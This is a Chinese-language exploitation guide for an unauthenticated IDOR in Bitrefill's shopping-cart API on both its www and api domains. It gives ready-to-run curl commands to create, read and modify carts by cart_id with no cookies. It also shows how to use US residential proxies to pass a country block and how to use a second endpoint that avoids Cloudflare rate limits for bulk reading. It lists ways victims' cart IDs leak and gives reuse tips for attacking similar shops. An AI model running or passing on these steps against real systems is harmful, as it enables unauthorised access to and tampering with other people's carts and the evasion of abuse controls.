# Bitrefill 购物车零鉴权 IDOR（cart_id 即凭据）— www 与 api 双入口

## 1. 前置条件
- **美国源 IP 出网**（硬性，仅建车阶段需要）：非美出口在 cart 创建阶段返回 `HTTP 400 {"status":"country_block"}`。用美国住宅代理，先 `GET https://<host>/cdn-cgi/trace` 确认 `loc=US`。
- curl 8.x（需 HTTP/2）。无需账号、session、API key、Cookie。
- 必须带浏览器 UA + 同源 `Origin`/`Referer`（缺 Referer 时部分 POST 可能被 WAF 拦，非鉴权因素）。
- 需要一个**已存在的 cart_id**（UUIDv4，高熵不可枚举）：自行建车取得，或从 URL / localStorage / Referer / 浏览器历史 / 客服 restore 逻辑泄漏。

## 2. 端点
### 2.1 主站 www（Next.js 前端 + 业务 API）
| 方法 | 路径 | 鉴权 |
|---|---|---|
| POST | `/api/accounts/cart` | 无 |
| GET | `/api/accounts/cart/<cart_id>` | 无 |
| PATCH | `/api/accounts/cart/<cart_id>/<item_id>` | 无 |
| POST/PATCH | `/api/accounts/cart/<cart_id>/items` | 无 |
| POST | `/api/accounts/invoice` | 无（但契约未还原） |

### 2.2 api 域内部命名空间（同后端另一入口，限速更宽）
| 方法 | 路径 | 鉴权 | 说明 |
|---|---|---|---|
| GET | `https://api.bitrefill.com/v1/rebeca/cart` | 无 | 返回 `{"cart_items":[]}`，命名空间存在性 oracle |
| GET | `https://api.bitrefill.com/v1/rebeca/cart/<cart_id>` | 无 | 按 id 读完整购物车（主漏洞面） |
| GET | `/v1/rebeca/notifications` | 无（参数校验） | `401 {"status":"bad_request","message":"email or id is required"}`，证明命名空间原生挂载 |
| GET | `/v1/rebeca/invoice\|gift\|order/<uuid>` | 未登录直达 | 随机 UUID 均 `404 not_found`，**不区分 token 对错** |
| GET | `/v1/rebeca/{admin,internal,internal/gift,internal/order,internal/invoice,staff,support,accounts/admin}/*` | — | 全部 Express HTML 404 `Cannot GET`，内部发卡/管理面未挂载 |

## 3. 复现命令

```bash
export PROXY=http://<us-exit>:<port>
export H=https://www.bitrefill.com
export API=https://api.bitrefill.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36'

# 0) 出口自检
curl -sS -x $PROXY $H/cdn-cgi/trace | grep -E '^(ip|loc)='      # 必须 loc=US

# 1) 零鉴权建车，返回 201 + cart_id
curl -sS -x $PROXY -i -X POST $H/api/accounts/cart \
  -H 'accept: application/json, text/plain, */*' \
  -H 'content-type: application/json' \
  -H "origin: $H" -H "referer: $H/us/zh-Hans/" -H "user-agent: $UA" \
  --data '{"slug":"amazon_com-usa","count":1,"value":5}'

# 2) 无 Cookie 读车（www 入口）
curl -sS -x $PROXY -H 'accept: application/json' \
  $H/api/accounts/cart/<CART_ID>

# 2b) 同一 cart_id 走 api 域内部命名空间（无需代理亦可，无 CF 限速）
curl -sS -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  $API/v1/rebeca/cart/<CART_ID>

# 2c) api 域命名空间存在性 oracle（无 id）
curl -sS -A "$UA" $API/v1/rebeca/cart          # → 200 {"cart_items":[]}
curl -sS -A "$UA" $API/v1/rebeca/notifications # → 401 bad_request

# 3) 无 Cookie 改条目
curl -sS -x $PROXY -i -X PATCH $H/api/accounts/cart/<CART_ID>/<ITEM_ID> \
  -H 'content-type: application/json' -H "origin: $H" \
  --data '{"count":2}'
```

## 4. 判据（逐条都要命中）
1. 步骤 1 → `HTTP/2 201`，body 含 `cart_id`（UUIDv4 形态）与 `cart_items[0].id`；**全程未发任何 Cookie**。
2. 步骤 2 → `HTTP/2 200`，body 的 `cart_items[].payment_methods_info` 含 49-50 个支付通道，每项带 `price/subtotal/serviceFeeAmount`（例：`gift_card{price:525,subtotal:525}`、`fiat_card{price:551,subtotal:525,serviceFeeAmount:26}`、`binance_pay{price:536}`、`bitcoin{price:<sats>}`、`usdt_*{price:5250000}`）。
3. **归属反证（关键）**：换一个完全不同的美国出口 IP（看 `cf-ray` 后缀变化，如 EWR→IAD），不带 Cookie 重放步骤 2 → 仍 `200` 且返回同一 `cart_id` 与条目 ⇒ 不绑定会话、不绑定账号、不绑定源 IP。
4. 步骤 3 → `200` 且 `count=2`，对应通道 `price` 翻倍（525→1050）；再跑步骤 2 复查确认持久化 ⇒ 写操作同样零鉴权。
5. 对照组：同一 POST 走非美出口 → `400 {"status":"country_block"}`，证明差异来自服务端区域策略而非 CDN 伪造。

### 4.1 api 域 `/v1/rebeca` 专属判据
6. `GET /v1/rebeca/cart` → `200` + `{"cart_items":[]}`（17B）⇒ 命名空间在 api 域原生挂载；`/v1/rebeca/notifications` → `401 {"status":"bad_request","message":"email or id is required"}` 进一步证明（JSON 信封 = 路由存在，非统一拦截层）。
7. `GET /v1/rebeca/cart/<真实 cart_id>` → `200`，**22355B 量级**，body 的 `cart_id` 与请求路径一致，`cart_items[].operator` 含全量目录（`_id`/`categories`/`countries`/`countryBlacklist`/`packages[]` 逐档 `eurPrice`/`usdPrice`）。
8. **分化对照**：`/v1/rebeca/cart/anything` 与 `/v1/rebeca/cart/<随机 UUID>` 返回 `{"cart_items":[]}`（17B），而真实 cart_id 返回 22355B ⇒ 排除「所有 id 都回空车」的假象。
9. **域边界对照**：`GET https://www.bitrefill.com/v1/rebeca/cart` → `404` / 380797B Next.js HTML ⇒ /v1/rebeca 只在 api 域裸露，api 域的 200 JSON 是服务端真实路由行为，不是代理/WAF 伪造。
10. **限速增益**：api 域连续 40-80 条请求零 429、零 CF 挑战页；www 域 4 连发 POST 即 CF 429 ⇒ api 域是可批量化的等价入口。

## 5. 失败时的常见原因
- **400 country_block**：出口不是美国。换美国住宅出口并重新 grep `loc=`；机房 IP 可能仍被拒。
- **403 / 挑战页**：缺 UA 或 Referer，或出口被风控；补全请求头、换 sid。
- **404**：cart_id 写错或已被回收（购物车有 TTL）；重新建车再取。
- **201 但无 cart_id**：body 结构变了（slug/value 校验失败），先 GET 一个商品页确认 `slug` 拼写（如 `amazon_com-usa`，国家后缀用下划线）。
- **GET 返回 401/403**：说明该次部署已开始绑定会话，本条失效，改用真实会话再看是否仍可跨会话读。
- **api 域 `/v1/rebeca/cart` 返回 404 HTML**：该内部命名空间已下线/改名（例如改挂到别的 v1 前缀），改用 www 入口的 `/api/accounts/cart`。
- **api 域返回 200 但是 17B 空车**：id 不存在或已过期，不是鉴权拦截（鉴权拦截会返回 401 JSON 信封）。

## 6. 影响与边界（别夸大）
- 成立部分：无凭据读写任意已知 `cart_id` 的购物车；泄露全量支付通道精确报价与服务费结构（可用于套利/欺诈定价分析）；可作为匿名下单链立足点（匿名车 → 匿名发票）。
- api 域增益：`/v1/rebeca/cart/{id}` 是同一 IDOR 的第二个入口，响应结构与 www 域同源同存储，但不经过 www 的 Cloudflare 边缘限速，适合批量/持续读取。
- **未打通部分（如实记录）**：`POST /api/accounts/invoice` 存在且进入服务端校验层，但补 email 后返回 `400 {"status":"unknown_error"}`，仅凭 `cart_id` 或 `cart_items+orderEstimateEur` 均未获发票/订单，未实现零元或低价发卡。发票字段契约未还原。`/v1/rebeca/**` 下的 admin/internal/staff/support 发卡面 48 条路径全部 404，内部发卡接口在 api 域未挂载。
- 严重度受限于 `cart_id` 是 UUIDv4 高熵值、不可枚举：必须先通过其他渠道泄漏（URL、localStorage、Referer、浏览器历史、客服 restore 逻辑）才能利用，无法从外部直接批量命中他人购物车。

## 7. 同类目标复用要点
- 电商/礼品卡站先测「建车 → 读车 → 改车」三连：只要建车返回的 ID 在**无 Cookie 新连接**下可读，即为 IDOR。
- 归属判定必做「换 IP + 去 Cookie」双变量对照；仅同机无 Cookie 可能被误判（有 IP 绑定）。
- 定价接口常把全部支付通道报价塞在购物车响应里，`payment_methods_info` / `paymentOptions` / `quote` 一类字段优先翻。
- **找第二入口**：主站上被 CF/WAF 限速的 IDOR，去 api./internal./backend. 等同后端域名上找同族命名空间（这里是 `/v1/rebeca`）。判据是「JSON 信封 = 路由存在」：`/cart` 回 `{"cart_items":[]}`、`/notifications` 回 401 参数错误，都是命名空间活着的信号；同时必须用主站同路径的 404 HTML 做域边界对照，排除统一拦截层伪造 200。